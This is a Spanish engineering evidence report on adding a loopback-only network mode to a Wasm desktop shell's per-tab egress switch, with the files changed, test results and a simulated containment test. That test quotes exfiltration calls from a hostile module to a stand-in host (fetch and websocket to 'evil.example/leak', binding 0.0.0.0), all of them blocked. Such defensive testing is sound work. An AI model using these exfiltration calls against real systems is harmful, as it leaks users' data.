# Evidencia AIR02 — Modo Solo Local (`LOCAL` / `EgressMode::LoopbackOnly`) en 3 estados

## Propiedad comprobada

Se amplía el selector de salida de red por pestaña/sesión en la barra confiable (`chrome`, botón en extremo derecho de la fila de direcciones y atajo `Ctrl+E`) de 2 a **3 estados**:

`RED OK` (`EgressMode::Standard`) → `LOCAL` (`EgressMode::LoopbackOnly`, ámbar) → `ESTANCO` (`EgressMode::Airgap`, rojo) → `RED OK`

- **En `LOCAL` (`EgressMode::LoopbackOnly`):**
  - Revoca de inmediato los permisos externos (`grants`), cancela los `fetch` en vuelo, cierra los canales `ws` activos y descarta confirmaciones de navegación externa pendientes (`PendingHostConfirm::ExternalNav`), **sin** cerrar los servicios locales efímeros `127.0.0.1:<puerto >= 1024>` ni descartar solicitudes `LocalPort`.
  - Bloquea toda salida a internet en el host (`allow_net_destination`, `net_fetch`, `fetch`/`ws` hacia hosts distintos de `127.0.0.1` — incluido `localhost` para evitar depender de DNS/hosts —, `https_download` externo, `load_wasm_inner`, `auto_mount_manifest`, `mount_manifest_bytes`, `evaluate_nav_request_for_session` y `report.nav_request` aun con gesto real de usuario). `desktop/loader.rs::load_url_into_tab` corta antes de `resolve_target` (cero DNS).
  - Permite servicios locales efímeros `127.0.0.1:<puerto >= 1024>` (incluyendo `allow_local_port` y tráfico TCP real) y `fetch`/`ws` estrictamente hacia `http://127.0.0.1` / `ws://127.0.0.1` bajo las políticas anti-SSRF/mismo-origen intactas (`FetchOriginPolicy`, `WsOriginPolicy`).
- **En `ESTANCO` (`EgressMode::Airgap`):** conserva el corte absoluto de red, incluido `127.0.0.1`, cerrando al instante listeners activos y devolviendo `LocalServerError::AirgapBlocked`.
- **Invariante «servidor local = solo `LOCAL`»:** autorizar un puerto local (`allow_local_port`) desde `Standard` pasa automáticamente la pestaña a **`LOCAL` (`EgressMode::LoopbackOnly`)**, revocando cualquier grant o conexión externa previa. Volver a `Standard` (`RED OK`) cierra cualquier servidor local activo de esa sesión, de modo que nunca coexisten servidor local y salida a internet en la misma pestaña.
- **Servidor local activo en segundo plano:** en `desktop/mod.rs`, las pestañas con puertos locales activos (`!active_local_ports(session).is_empty()`) siguen avanzando frames al cambiar de pestaña (sin entrada, portapapeles ni navegación), y `can_wait_for_input` no se duerme mientras `active_listeners > 0`.
- **Fail-closed:** volver de `LOCAL` o `ESTANCO` a `RED OK` **no** restaura los permisos previamente revocados.
- **Aislamiento por pestaña:** cambiar el modo en una pestaña no afecta a las pestañas vecinas.

## Archivos tocados

- Contratos (`wasos-protocol`, 0 deps, 0 `unsafe`):
  - `crates/wasos-protocol/src/net.rs` (`EgressMode::LoopbackOnly`, `next_cycle`, `allows_internet`, `allows_loopback`, `is_airgap`, `is_strict_loopback_host`)
  - `crates/wasos-protocol/src/display.rs` (`ChromeBarState::egress_mode`)
  - `crates/wasos-protocol/tests/display.rs`, `crates/wasos-protocol/tests/abi.rs`
- Proveedor (`wasos-net`):
  - `crates/wasos-net/src/lib.rs` (`NetService::close_internet_session`)
- Barra confiable (`wasos-display`):
  - `crates/wasos-display/src/chrome_rgba.rs`, `crates/wasos-display/src/sdl.rs` (render 3 estados: `RED OK` / `LOCAL` ámbar / `ESTANCO` rojo)
  - `crates/wasos-display/tests/display.rs` (`display_airgap_switch_chrome` verifica los 3 estados y colores)
- Host, wiring, escritorio y pruebas (`wasos-app`):
  - `crates/wasos-app/src/host/mod.rs` (`egress_modes: RefCell<BTreeMap<u64, EgressMode>>`)
  - `crates/wasos-app/src/host/net.rs` (`NetBackend::close_internet_session`, `set_session_egress_mode`, `cycle_session_egress_mode`, helpers `is_strict_loopback_{net,ws}_url`, enforcement en bridges y APIs)
  - `crates/wasos-app/src/wiring/net.rs` (`NetAdapter::close_internet_session`)
  - `crates/wasos-app/src/host/https.rs`, `crates/wasos-app/src/host/browser.rs`, `crates/wasos-app/src/host/abi.rs`
  - `crates/wasos-app/src/desktop/mod.rs`, `crates/wasos-app/src/desktop/loader.rs` (`[LOCAL]` / `[ESTANCO]`, corte previo a DNS en `load_url_into_tab`, `last_gpu_frame`/`gpu_frame_key` con `EgressMode`)
  - `crates/wasos-app/tests/net.rs` (`loopback_only_server_and_local_fetch_ws`, `loopback_only_internet_exfiltration_attack`)
  - `crates/wasos-app/tests/gpu.rs`, `crates/wasos-app/tests/gpu_window.rs`, `crates/wasos-app/tests/streaming.rs` (literales `ChromeBarState`)
- Mapa vivo y docs:
  - `AI_CONTEXT.md`, `SECURITY.md`, `ROADMAP_CHECKLIST.md`, `docs/evidence/AIR02.md`

## Entorno

- Destino de compilación y pruebas: **`./dev --remote`** (Debian 13 `x86_64` Xeon, `sccache` 90.00 % hit rate).
- Comprobación de mapa vivo ejecutada con `python3 scripts/gen-ai-context.py --check`.

## Comandos exactos y resultados

| Comando | Resultado |
| --- | --- |
| `python3 scripts/gen-ai-context.py && python3 scripts/gen-ai-context.py --check` | `exit 0` |
| `./dev --remote case wasos-protocol display_types --test display` | `ok` (`0.00s`) |
| `./dev --remote case wasos-display display_airgap_switch_chrome --test display` | `ok` (`0.00s`, 0 warnings) |
| `./dev --remote case wasos-app loopback_only_server_and_local_fetch_ws --test net --all-features` | `ok` (`0.11s`) |
| `./dev --remote case wasos-app loopback_only_internet_exfiltration_attack --test net --all-features` | `ok` (`0.05s`) |
| `./dev --remote case wasos-app local_port_loopback_roundtrip --test net --all-features` | `ok` (`0.06s`) |
| `./dev --remote case wasos-app local_port_bind_escape_attack --test net --all-features` | `ok` (`0.30s`) |
| `./dev --remote case wasos-app ephemeral_dev_server_ui --test net --all-features` | `ok` (`1.29s`) |
| `./dev --remote case wasos-app ephemeral_dev_server_isolation_attack --test net --all-features` | `ok` (`0.75s`) |
| `./dev --remote gate` *(actualizado tras paso automático a `LOCAL` y servicio en segundo plano)* | `exit 0` (`6m32s`; `sccache` 89.56 % hit rate) |

## Incidencias corregidas durante la verificación

1. `crates/wasos-app/src/desktop/mod.rs`: actualización del tipo explícito `last_gpu_frame` de `(bool, bool)` a `(wasos_protocol::EgressMode, bool)`.
2. `crates/wasos-display/tests/display.rs`: eliminación de un import `EgressMode` sin usar en `display_chrome_rgba`.
3. `crates/wasos-app/tests/net.rs`: ajuste de firmas en los nuevos tests (`wasos_app::boot()`, `FetchRequest::new(url, method, headers, body)`, `FetchPoll::Ready`, espera asíncrona de conexión WS, orden `allow_local_port` tras `load_local_wasm` y `FetchMethod::Get = 1` en WAT).
4. `crates/wasos-protocol/tests/abi.rs`: calificación `wasos_protocol::EgressMode::Standard` en dos literales `ChromeBarState`.

## Ataque simulado y observación de contención

En `loopback_only_internet_exfiltration_attack`:
- Con `evil.example:443` concedido previamente, un `fetch` lento en vuelo y un `ws` activo hacia `evil.example` en `victim`, pasar a `EgressMode::LoopbackOnly` dejó `net_grant_count == Ok(0)`, `fetch_stats().inflight_requests == 0` y `ws_stats().active_channels == 0`.
- Un módulo Wasm hostil en `victim`, con foco real y `MouseDown`, ejecutó `fetch_start("https://evil.example/leak")`, `fetch_start("http://localhost:8080/leak")`, `ws_open("wss://evil.example/leak")`, `local_listen("0.0.0.0", 7788)` y `nav_request(1, "https://evil.example/leak")`: todos los calls devolvieron `-5`, `rep.nav_request` fue `None` y los contadores de transporte no registraron llamadas nuevas.
- Todas las APIs directas del host (`allow_net_destination`, `net_fetch` con `SimNetwork` y `connections().is_empty()`, `start_dynamic_fetch` y `open_dynamic_ws` a `evil.example` y `localhost`, `https_download` a IP pública, `navigate_and_load_wasm` y `evaluate_nav_request_for_session` a `evil.example`) rechazaron los intentos en `victim`.
- La pestaña vecina `neighbor` en `Standard` siguió pudiendo conceder `good.example:443` y completar `net_fetch` (`200 OK`).
- Volver `victim` a `Standard` no restauró permisos (`net_grant_count == Ok(0)`).

## Riesgos residuales y relevo

- En modo **`LOCAL` (`LoopbackOnly`)**, la pestaña Wasm no puede enviar datos a internet, pero **otros procesos locales de la máquina** sí pueden conectarse a `127.0.0.1:<puerto>` y reenviar lo que lean (tráfico HTTP en claro sobre loopback). Para aislamiento absoluto (incluido `127.0.0.1`) sigue disponible **`ESTANCO` (`Airgap`)**.
- **Estado de fase:** con `AIR02` queda completada **M36 (Modo estanco y servicios locales efímeros)**. Próximo paso: decisión del usuario (prueba visual SDL3 local de `Ctrl+E` y `devserver.wasm`, commit o activación de la siguiente fase).
